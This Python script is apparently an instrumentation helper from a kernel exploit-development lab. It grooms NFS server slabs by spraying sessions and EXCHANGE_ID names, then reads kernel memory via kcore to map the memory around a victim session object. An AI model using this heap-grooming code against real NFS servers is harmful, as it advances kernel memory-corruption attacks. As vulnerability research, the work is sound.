#!/usr/bin/env python3
"""e1_inst: ONE instrumented victim. Finds the slot page X via kcore and
reports the cache/class/content of X-2..X+2, plus the addresses of sprayed
64-byte EXCHANGE_ID names (magic scan). No exploit decisions."""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ["SAC"] = os.environ.get("E1_SAC", "0")
os.environ["GUARD"] = os.environ.get("E1_GUARD", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402

DROP = int(os.environ.get("E1_DROPFILL", "1"))
NAMES = int(os.environ.get("E1_CLIENTS", "0"))
POST = int(os.environ.get("E1_POSTSPRAY", "0"))
TAG = int(os.environ.get("E1_TAG", "0x434C0000"), 0)

K = T.KCX


def page_info(pg):
    try:
        p = K.page(pg)
    except Exception:                                    # noqa: BLE001
        return "unmapped", None
    if not p or (p["inuse"] == 0 and p["objects"] == 0):
        return "free/pt", p
    known = {42: "k96", 64: "k64", 32: "k128", 21: "k192", 16: "k256",
             8: "k512", 4: "k1k", 2: "k2k", 1: "k4k", 512: "k8",
             256: "k16", 128: "k32"}
    return known.get(p["objects"], "obj%d" % p["objects"]), p


def content(pg):
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        return dict(err=1)
    canon = sum(1 for i in range(0, 0xFF8, 8)
                if 0xFFFF800000000000 <=
                struct.unpack_from("<Q", mem, i)[0] < 0xFFFFFF0000000000)
    return dict(canon=canon, nz=sum(1 for b in mem if b),
                q0=[hex(struct.unpack_from("<Q", mem, i)[0])
                    for i in range(0, 32, 8)])


def find_magic(tag):
    """Absolute addresses of our 64-byte name magics (bounded kcore scan)."""
    out = []
    magic = struct.pack("<I", tag)
    for lo, hi, off in T.SEGS:
        if not (0xffff800000000000 <= lo < 0xffffc00000000000):
            continue
        if hi - lo > 0x400000000:
            continue
        a = lo
        while a < hi and len(out) < 40:
            n = min(1 << 25, hi - a)
            T.KCF.seek(off + (a - lo))
            try:
                data = T.KCF.read(n)
            except OSError:
                a += n
                continue
            pos = data.find(magic)
            while pos >= 0 and len(out) < 40:
                v = a + pos
                if v % 0x40 == 0 and data[pos + 4:pos + 8] == b"\x01\x00\x00\x00":
                    out.append(v)
                pos = data.find(magic, pos + 1)
            a += n - 0x40
    return out


def main():
    ch = T._new_chain()
    if int(os.environ.get("E1_ENSURE", "0")):
        import tf2_chain as TC
        print("[inst] slab96 before: %r" %
              (TC.slabinfo().get("kmalloc-96"),), flush=True)
        import tf2_chain as TC
        for _r in range(4):
            sl = TC.slabinfo().get("kmalloc-96") or {}
            if sl and sl.get("free", 1) <= 0:
                break
            print("[inst] fill round %d (free=%s)" %
                  (_r, sl.get("free")), flush=True)
            ch.fill96(why="e1 ensure %d" % _r)
        print("[inst] slab96 after: %r" %
              (TC.slabinfo().get("kmalloc-96"),), flush=True)
        print("[inst] slab64 after: %r" %
              (TC.slabinfo().get("kmalloc-64"),), flush=True)
    else:
        ch.fill96(why="inst")
    SAT96 = int(os.environ.get("E1_SAT96", "0"))
    SAT64 = int(os.environ.get("E1_SAT64", "0"))
    if SAT96 or SAT64:
        import e1_tmpbuf as E
        if SAT96:
            n96 = E.saturate_96(ch, SAT96)
            print("[inst] sat96 %d free96=%s" %
                  (n96, E.slab_free("kmalloc-96")), flush=True)
        if SAT64:
            done = 0
            while E.slab_free("kmalloc-64") not in (0, None) and done < SAT64:
                _s, made = E.spray_names(ch, min(256, SAT64 - done),
                                         tag=0x52520000, sock=ch.cn)
                if not made:
                    break
                done += made
            print("[inst] sat64 %d free64=%s" %
                  (done, E.slab_free("kmalloc-64")), flush=True)
    if DROP:
        ok = 0
        for sid in list(getattr(ch, "fill_sids", [])):
            st, _b, _f = ch.cn.call([C2.op_destroy_session(sid)],
                                    label="destroy")
            ok += (st == Z.E_OK)
        ch.fill_sids = []
        print("[inst] destroyed %d fillers" % ok, flush=True)
    keep = []
    sock = ch.cn
    if NAMES:
        import e1_tmpbuf as E
        ss, made = E.spray_names(ch, NAMES, tag=TAG, sock=sock)
        if ss is not sock:
            keep.append(ss)
        print("[inst] names %d" % made, flush=True)
    sid = T.build_victim(ch, None, index=96)
    if POST:
        import e1_tmpbuf as E
        _s, made = E.spray_names(ch, POST, tag=0x50530000, sock=sock)
        print("[inst] post names %d" % made, flush=True)
    sl = K.sess(sid)
    print("[inst] sid=%s sess=%s" % (sid.hex()[:12],
                                     "None" if sl is None else hex(sl)),
          flush=True)
    if sl:
        slots = [K.q(sl + 176 + 8 * i) for i in range(42)]
        X = slots[0] & ~0xFFF
        print("[inst] X=%#x slot0=%#x hdr_se_slots_off=%#x" %
              (X, slots[0], slots[0] & 0xFFF), flush=True)
        for d in (-2, -1, 1, 2):
            cls, p = page_info(X + d * 0x1000)
            print("[inst] X%+d %#x cls=%s p=%s c=%s" %
                  (d, X + d * 0x1000, cls, p, content(X + d * 0x1000)),
                  flush=True)
    if NAMES or POST:
        addrs = find_magic(TAG if NAMES else 0x50530000)
        pgs = sorted({a & ~0xFFF for a in addrs})
        print("[inst] name addrs %d pages %d: %s" %
              (len(addrs), len(pgs), [hex(p) for p in pgs[:10]]), flush=True)
        if sl:
            X = slots[0] & ~0xFFF
            near = [hex(a) for a in addrs if abs(a - X) < 0x8000]
            print("[inst] near X: %s  at X+0x1000: %s" %
                  (near, hex(X + 0x1000) in [hex(p) for p in pgs]), flush=True)
    T._drop_chain(ch)
    for s in keep:
        try:
            s.close()
        except Exception:                                # noqa: BLE001
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
